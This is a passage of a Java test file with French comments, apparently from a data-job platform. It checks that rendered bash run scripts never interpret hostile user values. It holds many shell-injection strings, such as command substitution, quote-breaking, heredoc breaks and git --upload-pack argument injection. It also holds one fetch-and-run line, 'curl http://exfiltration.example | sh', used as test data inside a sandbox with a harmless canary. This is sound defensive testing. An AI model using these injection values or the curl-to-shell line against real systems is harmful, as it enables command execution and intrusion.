                            + s.dir.resolve("tmp") + "/staged\"}}",
                    "--extra_package=" + ws + "/dep $(graal_pwned).whl",
                    "--extra_package=" + ws + "/files/outil'x'`graal_pwned`.whl",
                    "--extra_package=" + built + "/construit $(graal_pwned).whl"), parameters));
            assertThat(s.stdout).contains("TaskManagers : 3 paquet(s) envoyé(s)")
                    .contains(ws + "/requirements.txt : pour le pilote seulement.");
        }));
        cases.add(new Case("beam python (FlinkRunner, aucun paquet déposé)", "beam-python.run.sh.yaml.ftl", dir -> {
            BeamOptions o = (BeamOptions) TemplateModels.options("beam-python-flink");
            Map<String, Object> root = model(o);
            writeOverview(dir, 2);
            Path jar = dir.resolve("job-server.jar");
            write(jar, "jar");
            root.put(SANDBOX_ENV, Map.of("BEAM_FLINK_JOB_SERVER_JAR", jar.toString()));
            return root;
        }, s -> {
            assertThat(s.calls.stream().filter(c -> c.getFirst().equals("pip3") && c.contains("wheel")).toList())
                    .as("aucune construction sans sdist ni setup.py").isEmpty();
            // Aucun argument vide à la place des paquets : la liste suit directement la configuration du harnais.
            s.assertCall("python3", List.of("--environment_config={\"command\":\"/opt/apache/beam/boot\",\"env\":{\"PIP_NO_INDEX\":\"1\",\"PIP_FIND_LINKS\":\""
                    + s.dir.resolve("tmp") + "/staged\"}}"), null, parameters);
            assertThat(s.stdout).contains("TaskManagers : 0 paquet(s) envoyé(s)");
        }));
        for (String type : List.of("apachehadoop", "apachemapreduce")) {
            cases.add(new Case(type, "hadoop.jar.run.sh.yaml.ftl", dir -> {
                JvmOptions o = (JvmOptions) TemplateModels.options(type);
                o.setMainClassName("fr.example.WordCount$(graal_pwned)");
                o.setProperties(hostileProperties);
                return jvmModel(o);
            }, s -> {
                s.assertCall("/opt/hadoop/bin/hadoop", List.of("jar"), "/workspace/app/main $(graal_pwned).jar", List.of());
                s.assertCall("/opt/hadoop/bin/hadoop", List.of(), "fr.example.WordCount$(graal_pwned)", List.of());
                s.assertCall("/opt/hadoop/bin/hadoop", List.of(), "-D", List.of("graal.sonde=v' ; graal_pwned ; '\n$(graal_pwned)"));
                s.assertCall("/opt/hadoop/bin/hadoop", List.of(), "graal.sonde=v' ; graal_pwned ; '\n$(graal_pwned)", parameters);
            }));
        }
        cases.add(new Case("apachesqoop", "sqoop.run.sh.yaml.ftl", dir -> {
            SqoopOptions o = (SqoopOptions) TemplateModels.options("apachesqoop");
            o.setCommand("import --connect 'jdbc:postgresql://h/d?$(graal_pwned)' --query \"SELECT 1 WHERE \\$CONDITIONS; graal_pwned\" --target-dir '`graal_pwned`' -m 1");
            o.setPasswordEnv("DB_PASSWORD");
            // Le secret du job, tel que pull-secrets-and-files le dépose : sa valeur est une donnée.
            try {
                Path secrets = dir.resolve("workspace/secrets/unseal.properties");
                Files.createDirectories(secrets.getParent());
                Files.writeString(secrets, "DB_PASSWORD=x$(graal_pwned)'`graal_pwned`\n", StandardCharsets.UTF_8);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            return jvmModel(o);
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-sqoop/sqoop_facade.py", concat(List.of("import",
                    "--connect", "jdbc:postgresql://h/d?$(graal_pwned)", "--query", "SELECT 1 WHERE $CONDITIONS; graal_pwned",
                    "--target-dir", "`graal_pwned`", "-m", "1", "--password-env", "DB_PASSWORD"), parameters));
            assertThat(s.stdout).contains("1 secret(s) du job exposé(s)");
        }));
        cases.add(new Case("apachesqoop (connexion du projet)", "sqoop.run.sh.yaml.ftl", dir -> {
            SqoopOptions o = (SqoopOptions) TemplateModels.options("apachesqoop");
            o.setCommand("import --table 'conso$(graal_pwned)' --hive-import --hive-table demo.conso");
            o.setPasswordEnv(null);
            o.setConnectionId("cnx-1");
            Map<String, Object> root = jvmModel(o);
            // SqoopConnections : URL et utilisateur viennent de la connexion (un utilisateur peut tout contenir).
            root.put(SqoopConnections.MODEL, Map.of("url", "jdbc:postgresql://h:5432/d?x=$(graal_pwned)",
                    "username", "lecteur' ; graal_pwned ; '", "passwordEnv", SqoopConnections.PASSWORD_ENV));
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-sqoop/sqoop_facade.py", concat(List.of("import",
                "--table", "conso$(graal_pwned)", "--hive-import", "--hive-table", "demo.conso",
                "--connect", "jdbc:postgresql://h:5432/d?x=$(graal_pwned)", "--username", "lecteur' ; graal_pwned ; '",
                "--password-env", SqoopConnections.PASSWORD_ENV), parameters))));
        cases.add(new Case("apachesqoop (incrémental, dernière valeur relue d'un run)", "sqoop.run.sh.yaml.ftl", dir -> {
            SqoopOptions o = (SqoopOptions) TemplateModels.options("apachesqoop");
            o.setCommand("import --table conso --hive-import --hive-table demo.conso --incremental append --check-column id");
            o.setPasswordEnv(null);
            Map<String, Object> root = jvmModel(o);
            // SqoopIncremental : la valeur vient des résultats DÉCLARÉS par un run précédent, donc de son code.
            root.put(SqoopIncremental.MODEL, "41' ; graal_pwned ; '$(graal_pwned)");
            return root;
        }, s -> s.assertCall("/opt/spark/bin/spark-submit", List.of(), "/tmp/graal-sqoop/sqoop_facade.py", concat(List.of("import",
                "--table", "conso", "--hive-import", "--hive-table", "demo.conso", "--incremental", "append", "--check-column", "id",
                "--last-value", "41' ; graal_pwned ; '$(graal_pwned)"), parameters))));
        cases.add(new Case("hive (distribué)", "hive.run.sh.yaml.ftl", dir -> {
            HiveOptions o = (HiveOptions) TemplateModels.options("hive-distribue");
            o.setLines(List.of("SELECT '$(graal_pwned)';"));
            // spark.authenticate (réservé au mode distribué) écarté de la conf de l'utilisateur, jamais rendu.
            o.setConf(new TreeMap<>(Map.of("spark.graal.sonde", "v' ; graal_pwned ; '", "spark.authenticate", "false")));
            Map<String, Object> root = jvmModel(o);
            SparkDistributedMode.model(o, TemplateModels.instanceTypes(), "runkey", "graal-run").ifPresent(m -> root.put("sparkDistributed", m));
            return root;
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-sql", List.of("--master"), "spark://master.r-runkey.graal-run.svc.cluster.local:7077", List.of());
            s.assertCall("/opt/spark/bin/spark-sql", List.of(), "spark.graal.sonde=v' ; graal_pwned ; '", List.of());
            assertThat(s.calls).filteredOn(c -> c.get(0).equals("/opt/spark/bin/spark-sql")).isNotEmpty()
                    .noneMatch(c -> c.contains("spark.authenticate=false"));
        }));
        cases.add(new Case("hive", "hive.run.sh.yaml.ftl", dir -> {
            HiveOptions o = (HiveOptions) TemplateModels.options("hive");
            o.setLines(List.of("SELECT '$(graal_pwned)';", "-- `graal_pwned` ; graal_pwned", "x\ngraal_pwned\nEOF"));
            o.setConf(new TreeMap<>(Map.of("spark.graal.sonde", "v' ; graal_pwned ; '", "spark.master", "k8s://$(graal_pwned)")));
            return jvmModel(o);
        }, s -> {
            s.assertCall("/opt/spark/bin/spark-sql", List.of(), "spark.graal.sonde=v' ; graal_pwned ; '", List.of());
            s.assertCall("/opt/spark/bin/spark-sql", List.of(), "-f", List.of());
            assertThat(s.stdout).contains("conf ignorée (sans objet dans un seul pod) : spark.master\n");
        }));
        cases.add(new Case("pulsar", "pulsar.run.sh.yaml.ftl", dir -> {
            PulsarJobOptions o = (PulsarJobOptions) TemplateModels.options("pulsar");
            o.setMainClassName("fr.example.Flux$(graal_pwned)");
            o.setProperties(hostileProperties);
            // mkdir est enregistré, pas lancé : le dossier du journal du broker doit déjà exister.
            try {
                Files.createDirectories(dir.resolve("tmp/pulsar/logs"));
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
            return jvmModel(o);
        }, s -> {
            s.assertCall("/usr/local/bin/graal-pulsar-start", List.of("--advertised-address", "127.0.0.1"), null, List.of());
            s.assertCall("/pulsar/bin/pulsar-admin", List.of("--admin-url", "http://127.0.0.1:8080", "topics", "create",
                    "persistent://public/default/entrees"), null, List.of());
            s.assertCall("java", List.of(), "fr.example.Flux$(graal_pwned)", parameters);
            s.assertCall("java", List.of(), "-Dgraal.sonde=v' ; graal_pwned ; '\n$(graal_pwned)", List.of());
        }));
        cases.add(new Case("flink (cluster standalone, client)", "flink.run.sh.yaml.ftl", dir -> {
            FlinkOptions o = (FlinkOptions) TemplateModels.options("flink-standalone");
            o.setMainClassName("fr.example.Pipeline$(graal_pwned)");
            o.setConf(new TreeMap<>(Map.of("pipeline.name", "2\" ; graal_pwned ; \"\n$(graal_pwned)")));
            Map<String, Object> root = model(o);
            root.put("main_file", resolved(FILE));
            root.put("libraries", List.of());
            root.put("localRuntime", LocalRuntimeMode.model(o, TemplateModels.instanceTypes()));
            root.put(RunFlinkCluster.MODEL, RunFlinkCluster.model(TemplateModels.KEY, FlinkClusterSpec.of(o).orElseThrow(),
                    TemplateModels.instanceTypes(), o.getConf(), "registry.example.com/graal-runtime/flink:1"));
            writeOverview(dir, 2);
            return root;
        }, s -> {
            s.assertCall("/opt/flink/bin/flink", List.of("run", "-m", "fjm-runkey:8081", "-p", "8"), null, List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-Dpipeline.name=2\" ; graal_pwned ; \"\n$(graal_pwned)"), null, List.of());
            s.assertCall("/opt/flink/bin/flink", List.of("-c", "fr.example.Pipeline$(graal_pwned)"), "/workspace/" + FILE, parameters);
        }));

        cases.add(new Case("knime", "knime.run.sh.yaml.ftl", dir -> {
            KnimeOptions o = (KnimeOptions) TemplateModels.options("knime");
            o.setWorkflow("Flux $(graal_pwned)");
            o.setPreferences(new TreeMap<>(Map.of("/instance/cle'$(graal_pwned)", "valeur\" ; graal_pwned ; '")));
            Map<String, Object> root = model(o);
            root.put("archive", resolved("flux $(graal_pwned).knwf"));
            // L'archive existe dans /workspace (posée par l'init-container) : sinon le script refuse (code 2).
            write(dir.resolve("workspace/flux $(graal_pwned).knwf"), "PK");
            return root;
        }, s -> {
            // Lot L05 : KNIME lit l'archive lui-même (-workflowFile), un seul argument, intact.
            s.assertCall("knime", List.of(), "/workspace/flux $(graal_pwned).knwf", List.of("-preferences=" + s.dir.resolve("tmp") + "/knime-preferences.epf"));
            assertThat(s.file("tmp/knime-preferences.epf"))
                    .isEqualTo("/instance/cle'$(graal_pwned)=valeur\" ; graal_pwned ; '\n");
        }));

        cases.add(new Case("sas", "sas.run.sh.yaml.ftl", dir -> {
            SASOptions o = (SASOptions) TemplateModels.options("sas");
            o.setLines(List.of("data a; x = \"$(graal_pwned)\"; run;"));
            return model(o);
        }, s -> s.assertCall("graal-sas", List.of("run", "/etc/graal-sas/program.sas", "--out"), "/workspace/out",
                List.of("--files", s.dir.resolve("workspace").toString(), "--secrets",
                        s.dir.resolve("workspace") + "/secrets/unseal.properties"))));

        // Projet SAS (2026-10-19) : programme principal, nom de l'archive, publication — valeurs hostiles (la
        // validation de SasPrograms est contournée ici : le gabarit doit tenir seul). Chacune arrive intacte, en un
        // argument ; celles de l'utilisateur qui pourraient commencer par « - » sont en --option=valeur.
        String program = "prog $(graal_pwned) 'x'.sas";
        String output = "s3://energie-demo/r$(graal_pwned)`graal_pwned`";
        cases.add(new Case("sas (projet en archive)", "sas.run.sh.yaml.ftl", dir -> {
            SASOptions o = (SASOptions) TemplateModels.options("sas-projet");
            o.setProgram(program);
            o.setOutput(output);
            Map<String, Object> root = model(o);
            ResolvedLibrary archive = resolved("proj $(graal_pwned) 'x'.zip");
            archive.setLibrary(o.getArchive());
            root.put(SasRunModel.MODEL, SasRunModel.model((Job) root.get("job"), (JobRun) root.get("run"), List.of(archive), false));
            return root;
        }, s -> {
            String workspace = s.dir.resolve("workspace").toString();
            s.assertCall("graal-sas", List.of("run", program, "--autoexec", "/etc/graal-sas/program.sas", "--out"), "/workspace/out",
                    List.of("--files", workspace, "--secrets", workspace + "/secrets/unseal.properties",
                            "--project-zip", workspace + "/proj $(graal_pwned) 'x'.zip", "--project-dir", workspace + "/project",
                            "--publish", output + "/Job-de-test/run-id"));
        }));
        cases.add(new Case("sas (projet en dépôt git)", "sas.run.sh.yaml.ftl", dir -> {
            SASOptions o = (SASOptions) TemplateModels.options("sas-git");
            o.getRepository().setUrl("https://git.example/$(graal_pwned)';graal_pwned;'");
            o.getRepository().setRevision("--upload-pack=graal_pwned $(graal_pwned)");
            o.getRepository().setPath("-sous dossier\n$(graal_pwned)");
            o.getRepository().setUsername("lecteur\" ; graal_pwned ; \"");
            return model(o);
        }, s -> {
            String workspace = s.dir.resolve("workspace").toString();
            s.assertCall("graal-sas", List.of("run", "main.sas", "--out"), "/workspace/out",
                    List.of("--files", workspace, "--secrets", workspace + "/secrets/unseal.properties",
                            "--project-git", "https://git.example/$(graal_pwned)';graal_pwned;'",
                            "--git-revision=--upload-pack=graal_pwned $(graal_pwned)", "--git-subdir=-sous dossier\n$(graal_pwned)",
                            "--git-user=lecteur\" ; graal_pwned ; \"", "--project-dir", workspace + "/project"));
        }));

        cases.add(new Case("database-migration", "database-migration.run.sh.yaml.ftl", dir -> {
            DatabaseMigrationOptions o = (DatabaseMigrationOptions) TemplateModels.options("database-migration");
            o.getRepository().setUsername("lecteur\" ; graal_pwned ; \"");
            o.getRepository().setRevision("main $(graal_pwned)");
            o.getRepository().setUrl("--upload-pack=graal_pwned");
            o.getRepository().setPath("/changelogs $(graal_pwned)");
            o.setDataWarehouseId("dwh`graal_pwned`");
            Map<String, Object> root = model(o);
            root.remove("initContainers");
            return root;
        }, s -> {
            s.assertCall("git", List.of("clone", "-c", "credential.username=lecteur\" ; graal_pwned ; \""), null, List.of());
            s.assertCall("git", List.of("--branch", "main $(graal_pwned)", "--depth", "1", "--", "--upload-pack=graal_pwned"), "/workspace/repository", List.of());
            s.assertCall("curl", List.of(), "/api/v1/datawarehouses/dwh`graal_pwned`/changes", List.of("-S", "-f"));
        }));

        return cases.stream();
    }

    @ParameterizedTest(name = "{0}")
    @MethodSource("runScripts")
    @DisplayName("run.sh : rendu, relu dans sa ConfigMap, exécuté — aucune charge interprétée, chacune livrée intacte")
    void runScriptsNeverInterpretUserValues(Case c, @TempDir Path dir) throws Exception {
        assumeTrue(Files.isExecutable(BASH), "bash absent");
        Map<String, Object> root = c.model().apply(dir);
        String rendered = this.renderer.renderFromTemplateAsString(c.template(), root);
        @SuppressWarnings("unchecked")
        Map<String, Object> configMap = (Map<String, Object>) new Yaml(new SafeConstructor(new LoaderOptions())).load(rendered);
        @SuppressWarnings("unchecked")
        String runSh = ((Map<String, String>) configMap.get("data")).get("run.sh");
        assertThat(runSh).as("run.sh de la ConfigMap").startsWith("#!/bin/bash");

        // Une seule passe : le dossier temporaire lui-même est sous /tmp.
        String sandboxed = Pattern.compile("/workspace|/tmp/").matcher(runSh).replaceAll(m -> Matcher.quoteReplacement(
                m.group().equals("/workspace") ? dir.resolve("workspace").toString() : dir.resolve("tmp") + "/"));
        @SuppressWarnings("unchecked")
        Map<String, String> env = (Map<String, String>) root.getOrDefault(SANDBOX_ENV, Map.of());
        Sandbox sandbox = Sandbox.run(dir, sandboxed, env);
        sandbox.assertNothingInjected();
        c.expectations().accept(sandbox);
    }

    // --- les init-containers en /bin/sh : script fixe, valeurs par l'environnement ---------------

    @Test
    @DisplayName("low-code : le mode (et les identifiants) arrivent par env, le script fixe les relit intacts")
    void lowCodeInitContainer(@TempDir Path dir) throws Exception {
        assumeTrue(Files.isExecutable(BASH), "bash absent");
        Map<String, Object> root = TemplateModels.prepared(TemplateModels.job(TemplateModels.options("lowcode-pandas")));
        String mode = "pandas\nEOF\ngraal_pwned\n$(graal_pwned)";
        ((Job) root.get("job")).getMetadata().set("mode", mode);
        Map<String, Object> container = initContainer(root, "low-code");
        String script = script(container);
        assertThat(script).doesNotContain("graal_pwned");

        Sandbox sandbox = Sandbox.run(dir, heredocBody(script), env(container));
        sandbox.assertNothingInjected();
        sandbox.assertCall("curl", List.of("-XPOST", "--form", "job_id=job-id", "--form", "run_id=run-id"), null, List.of());
        sandbox.assertCall("curl", List.of(), "/api/v1/code?download&source=etl&destination=" + mode, List.of("--output"));
    }

    @Test
    @DisplayName("sas : le programme est une DONNÉE de la ConfigMap (program.sas), relue octet pour octet ; run.sh ne le contient pas")
    void sasProgramIsDataInTheConfigMap() throws Exception {
        SASOptions options = (SASOptions) TemplateModels.options("sas");
        List<String> lines = new ArrayList<>(List.of("data work.a; /* $(graal_pwned) */", "OTT", "EOF", "`graal_pwned`",
                "  x = 'l''apostrophe'; y = \"guillemet \\\" \"; z = '\\t';", "</script>   \u2028 fin", "run;"));
        lines.addAll(PAYLOADS);
        options.setLines(lines);
        Map<String, Object> root = TemplateModels.prepared(TemplateModels.job(options));
        String rendered = this.renderer.renderFromTemplateAsString("sas.run.sh.yaml.ftl", root);
        @SuppressWarnings("unchecked")
        Map<String, Object> configMap = (Map<String, Object>) new Yaml(new SafeConstructor(new LoaderOptions())).load(rendered);
        @SuppressWarnings("unchecked")
        Map<String, String> data = (Map<String, String>) configMap.get("data");
        assertThat(data).containsOnlyKeys("run.sh", "program.sas");
        assertThat(data.get("program.sas")).isEqualTo(String.join("\n", lines) + "\n");
        assertThat(data.get("run.sh")).doesNotContain("graal_pwned").doesNotContain("OTT");
        assertThat(rendered).doesNotContain("sas-code");
    }

    // --- le mode debug ---------------------------------------------------------------------------

    @Test
    @DisplayName("debug : la métadonnée debugCommands n'est plus jamais recopiée dans le script")
    void debugCommandsAreNeverRendered() throws Exception {
        PythonOptions options = (PythonOptions) TemplateModels.options("python");
        Job job = TemplateModels.job(options);
        job.getMetadata().set("debug", "all");
        job.getMetadata().set("debugCommands", new ArrayList<>(List.of("graal_pwned\ncurl http://exfiltration.example | sh")));
        String runSh = this.renderer.renderFromTemplateAsString("python.run.sh.ftl", TemplateModels.prepared(job));
        assertThat(runSh).contains("echo \"DEBUG\"").contains("pip freeze")
                .doesNotContain("graal_pwned").doesNotContain("exfiltration");

        job.getMetadata().set("debug", "java");
        runSh = this.renderer.renderFromTemplateAsString("python.run.sh.ftl", TemplateModels.prepared(job));
        assertThat(runSh).contains("java -XshowSettings").doesNotContain("pip freeze").doesNotContain("graal_pwned");

        KubernetesJobSchedulerAdapter.enrichMetadataWithDebug(job);
        assertThat(job.getMetadata().any().get("debugCommands")).as("la plateforme n'y ajoute plus rien")
                .isEqualTo(List.of("graal_pwned\ncurl http://exfiltration.example | sh"));
    }

    // --- le garde-fou des gabarits ---------------------------------------------------------------

    /** Ce qu'un script peut interpoler SANS {@code shq} : valeurs de la plateforme, nombres, code par conception. */
    private static final Pattern ALLOWED = Pattern.compile(String.join("|",
            "r\".*",                                      // ${r"${VAR}"} : texte brut, pas une valeur
            ".*\\?c( \\+ '[a-z]+')?",                      // nombres
            "value\\?floor\\?c \\+ 'm'",
            "instanceTypes\\[job\\.options\\.[a-zA-Z]+\\]\\.cpus", // clé d'une table de la plateforme
            "(tenant|job|run)\\.id|job\\.projectId|namespace|sl\\.scratch", // identifiants et chemins de la plateforme
            "workspaceDir!\"/workspace\"",              // ADR 0085 : le /workspace d'un device agent, constante de la plateforme (EdgeRunSpecBuilder)
            "line|job\\.options\\.command|command"));     // LE code de l'utilisateur (bash, docker, hadoop, yarn)

    @Test
    @DisplayName("garde-fou : dans les scripts *.run.sh.ftl, toute interpolation passe par shq, sauf la liste blanche")
    void everyInterpolationInRunScriptsIsQuoted() throws IOException {
        Pattern interpolation = Pattern.compile("\\$\\{(?!shq\\()((?:[^{}]|\\{[^{}]*\\})*)\\}");
        List<String> offenders = new ArrayList<>();
        try (Stream<Path> files = Files.list(Path.of("src/main/resources/templates"))) {
            for (Path file : files.filter(p -> p.getFileName().toString().matches(".*\\.run\\.sh\\.ftl|debug\\.sh\\.ftl|local\\.prelude\\.sh\\.ftl")).sorted().toList()) {
                // Un bloc <#noparse> est du TEXTE pour FreeMarker (aucune interpolation) : le shell y lit ses propres
                // ${…} (runtime-build.run.sh.ftl, ADR 0097, tout l'environnement vient du conteneur).
                String text = Files.readString(file, StandardCharsets.UTF_8).replaceAll("(?s)<#--.*?-->", "")
                        .replaceAll("(?s)<#noparse>.*?</#noparse>", "");
                Matcher m = interpolation.matcher(text);
                while (m.find()) {
                    if (!ALLOWED.matcher(m.group(1)).matches()) {
                        offenders.add(file.getFileName() + " : ${" + m.group(1) + "}");
                    }
                }
            }
        }
        assertThat(offenders).as("interpolations sans shq").isEmpty();
    }

    /**
     * Entre guillemets doubles, les apostrophes de {@code shq} sont du texte : {@code "x ${shq(v)}"}
     * laisse bash interpréter un {@code $(…)} de la valeur. Trouvé ainsi dans {@code dbt.run.sh.ftl}
     * (la cible, dans un {@code echo "…"}) par le test d'exécution ci-dessus.
     */
    @Test
    @DisplayName("garde-fou : jamais de shq à l'intérieur de guillemets doubles")
    void shqIsNeverInsideDoubleQuotes() throws IOException {
        Pattern ftl = Pattern.compile("\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}");
        List<String> offenders = new ArrayList<>();
        try (Stream<Path> files = Files.list(Path.of("src/main/resources/templates"))) {
            for (Path file : files.filter(p -> p.getFileName().toString().endsWith(".ftl")).sorted().toList()) {
                String text = Files.readString(file, StandardCharsets.UTF_8).replaceAll("(?s)<#--.*?-->", "");
                for (String line : text.split("\n")) {
                    int at = line.indexOf("${shq(");
                    while (at >= 0) {
                        String before = ftl.matcher(line.substring(0, at)).replaceAll("").replaceAll("'[^']*'", "");
                        if (before.chars().filter(ch -> ch == '"').count() % 2 == 1) {
                            offenders.add(file.getFileName() + " : " + line.strip());
                        }
                        at = line.indexOf("${shq(", at + 1);
                    }
                }
            }
        }
        assertThat(offenders).as("shq entre guillemets doubles").isEmpty();
    }

    // --- outillage -------------------------------------------------------------------------------

    /** Le modèle d'un type JVM (createJvmFamilyResources) : jar principal et bibliothèque aux noms hostiles. */
    private static Map<String, Object> jvmModel(Options options) {
        Map<String, Object> root = model(options);
        root.put("main_file", resolved("app/main $(graal_pwned).jar"));
        root.put("libraries", List.of(resolved("app/dep $(graal_pwned).jar")));
        return root;
    }

    /** La vue d'ensemble du JobManager, là où le script la lit (sous /tmp, redirigé dans le bac à sable). */
    private static void writeOverview(Path dir, int taskManagers) {
        try {
            Path file = dir.resolve("tmp/graal-tmp/flink-overview.json");
            Files.createDirectories(file.getParent());
            Files.writeString(file, "{\"taskmanagers\":" + taskManagers + ",\"slots-total\":8}", StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new java.io.UncheckedIOException(e);
        }
    }

    private static Map<String, Object> model(Options options) {
        Job job = TemplateModels.job(options);
        job.setParameters(new ArrayList<>(PAYLOADS));
        Map<String, Object> root = TemplateModels.prepared(job);
        JobRun run = (JobRun) root.get("run");
        run.setParameters(new ArrayList<>(RUN_PARAMETERS));
        return root;
    }

    private static ResolvedLibrary resolved(String name) {
        ResolvedLibrary library = new ResolvedLibrary();
        library.setLibrary(new FileLibrary());
        library.setName(name);
        return library;
    }

    private static <T> List<T> concat(List<T> a, List<T> b) {
        List<T> all = new ArrayList<>(a);
        all.addAll(b);
        return all;
    }

    private static void write(Path file, String content) {
        try {
            Files.createDirectories(file.getParent());
            Files.writeString(file, content, StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new java.io.UncheckedIOException(e);
        }
    }

    @SuppressWarnings("unchecked")
    private Map<String, Object> initContainer(Map<String, Object> root, String name) {
        String rendered = this.renderer.renderFromTemplateAsString("job.yaml.ftl", root);
        Map<String, Object> job = (Map<String, Object>) new Yaml(new SafeConstructor(new LoaderOptions())).load(rendered);
        Map<String, Object> spec = (Map<String, Object>) ((Map<String, Object>) ((Map<String, Object>) job.get("spec")).get("template")).get("spec");
        return ((List<Map<String, Object>>) spec.get("initContainers")).stream()
                .filter(c -> name.equals(c.get("name"))).findFirst().orElseThrow();
    }

    @SuppressWarnings("unchecked")
    private static String script(Map<String, Object> container) {
        List<String> command = (List<String>) container.get("command");
        assertThat(command).hasSize(3);
        return command.get(2);
    }

    /** Le corps de {@code /bin/sh <<'EOF' … EOF} : le script que le shell interne exécute. */
    private static String heredocBody(String script) {
        List<String> lines = new ArrayList<>(List.of(script.split("\n", -1)));
        assertThat(lines.getFirst()).isEqualTo("/bin/sh <<'EOF'");
        while (!lines.getLast().equals("EOF")) {
            lines.removeLast();
        }
        return String.join("\n", lines.subList(1, lines.size() - 1)) + "\n";
    }

    /** L'environnement littéral du conteneur (les valeurs par secretKeyRef sont factices). */
    @SuppressWarnings("unchecked")
    private static Map<String, String> env(Map<String, Object> container) {
        Map<String, String> env = new LinkedHashMap<>();
        for (Map<String, Object> e : (List<Map<String, Object>>) container.getOrDefault("env", List.of())) {
            env.put(String.valueOf(e.get("name")), e.containsKey("value") ? String.valueOf(e.get("value")) : "secret-factice");
        }
        return env;
    }

    /** Un script bash exécuté sans PATH, ses appels enregistrés au lieu d'être lancés. */
    static final class Sandbox {

        private static final String PRELUDE = """
                # UNE écriture par enregistrement : un service lancé en arrière-plan (pulsar) écrit en même temps que le
                # script, et trois printf successifs s'entrelaçaient (appel de graal-pulsar-start perdu, CI du 2026-11-06).
                graal_record() { local r="$1" a; shift; for a in "$@"; do r+=$'\\037'"$a"; done; printf '%s\\036' "$r" >> "$GRAAL_SEC5_CALLS"; }
                command_not_found_handle() { graal_record GRAAL_CALL "$@"; printf 'graal-sortie\\n'; return 0; }
                graal_args() { graal_record GRAAL_ARGS "$@"; }
                graal_pwned() { printf 'SEC5-PWNED'; : > "$GRAAL_SEC5_CANARY"; }
                cd() { return 0; }
                # Ici, un service lancé en arrière-plan (pulsar : graal-pulsar-start &) est un appel enregistré qui se
                # termine seul. Le vrai kill le tuait parfois AVANT qu'il ait écrit son appel (3 % sous charge, mesuré le
                # 2026-11-05) : neutralisé, le « wait » qui le suit attend l'enregistrement.
                kill() { return 0; }
                /opt/spark/bin/spark-submit() { command_not_found_handle "$FUNCNAME" "$@"; }
                /opt/flink/bin/flink() { command_not_found_handle "$FUNCNAME" "$@"; }
                /opt/hadoop/bin/hadoop() { command_not_found_handle "$FUNCNAME" "$@"; }
                /opt/spark/bin/spark-sql() { command_not_found_handle "$FUNCNAME" "$@"; }
                /usr/local/bin/graal-pulsar-start() { command_not_found_handle "$FUNCNAME" "$@"; }
                /pulsar/bin/pulsar-admin() { command_not_found_handle "$FUNCNAME" "$@"; }
                /knime/knime() { command_not_found_handle "$FUNCNAME" "$@"; }
                """;
        private static final Pattern RECORD = Pattern.compile("(GRAAL_CALL|GRAAL_ARGS)((?:\\x1f[^\\x1e\\x1f]*)*)\\x1e");

        final String stdout;
        final String stderr;
        final Path dir;
        final List<List<String>> calls = new ArrayList<>();
        final List<List<String>> args = new ArrayList<>();

        private Sandbox(Path dir, String stdout, String stderr, String records) {
            this.dir = dir;
            this.stdout = stdout;
            this.stderr = stderr;
            Matcher m = RECORD.matcher(records);
            while (m.find()) {
                List<String> argv = m.group(2).isEmpty() ? List.of()
                        : List.of(m.group(2).substring(1).split("\u001f", -1));
                ("GRAAL_CALL".equals(m.group(1)) ? calls : args).add(argv);
            }
        }

        static Sandbox run(Path dir, String script, Map<String, String> env) throws IOException, InterruptedException {
            Files.createDirectories(dir.resolve("workspace"));
            Files.createDirectories(dir.resolve("tmp"));
            Files.writeString(dir.resolve("sec5-victim"), "intact", StandardCharsets.UTF_8);
            Path file = dir.resolve("sandbox.sh");
            Files.writeString(file, PRELUDE + script, StandardCharsets.UTF_8);
            ProcessBuilder builder = new ProcessBuilder(BASH.toString(), file.toString()).directory(dir.toFile())
                    .redirectError(dir.resolve("stderr.txt").toFile());
            builder.environment().clear();
            builder.environment().putAll(env);
            builder.environment().put("PATH", dir.resolve("sans-commande").toString());
            builder.environment().put("HOME", dir.toString());
            builder.environment().put("LANG", "C.UTF-8");
            builder.environment().put("GRAAL_SEC5_CANARY", dir.resolve("PWNED").toString());
            Path records = dir.resolve("appels.bin");
            Files.writeString(records, "", StandardCharsets.UTF_8);
            builder.environment().put("GRAAL_SEC5_CALLS", records.toString());
            Process process = builder.start();
            process.getOutputStream().close();
            String stdout = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            assertThat(process.waitFor(60, TimeUnit.SECONDS)).as("le script se termine").isTrue();
            return new Sandbox(dir, stdout, Files.readString(dir.resolve("stderr.txt"), StandardCharsets.UTF_8),
                    Files.readString(records, StandardCharsets.UTF_8));
        }

        void assertNothingInjected() throws IOException {
            assertThat(dir.resolve("PWNED")).as("témoin de graal_pwned (stderr : %s)", stderr).doesNotExist();
            assertThat(stdout).doesNotContain("SEC5-PWNED");
            assertThat(Files.readString(dir.resolve("sec5-victim"), StandardCharsets.UTF_8)).isEqualTo("intact");
            assertThat(calls.size() + args.size()).as("au moins un appel enregistré (stderr : %s)", stderr).isPositive();
        }

        List<String> records(String kind) {
            List<List<String>> all = "GRAAL_CALL".equals(kind) ? calls : args;
            assertThat(all).as(kind).isNotEmpty();
            return all.getLast();
        }

        /**
         * Un appel de {@code command} porte, dans cet ordre et chacun en UN argument : {@code before},
         * puis (si {@code suffix} n'est pas nul) un argument qui finit par {@code suffix}, puis {@code after}.
         */
        void assertCall(String command, List<String> before, String suffix, List<String> after) {
            List<List<String>> candidates = calls.stream().filter(c -> !c.isEmpty() && c.getFirst().equals(command)).toList();
            assertThat(candidates).as("appels de %s (stderr : %s)", command, stderr).isNotEmpty();
            boolean found = candidates.stream().anyMatch(call -> matches(call.subList(1, call.size()), before, suffix, after));
            assertThat(found).as("%s %s <…%s> %s parmi %s", command, before, suffix, after, candidates).isTrue();
        }

        private static boolean matches(List<String> argv, List<String> before, String suffix, List<String> after) {
            for (int i = 0; i <= argv.size(); i++) {
                int at = i;
                if (at + before.size() > argv.size() || !argv.subList(at, at + before.size()).equals(before)) {
                    continue;
                }
                at += before.size();
                if (suffix != null) {
                    if (at >= argv.size() || !argv.get(at).endsWith(suffix)) {
                        continue;
                    }
                    at++;
                }
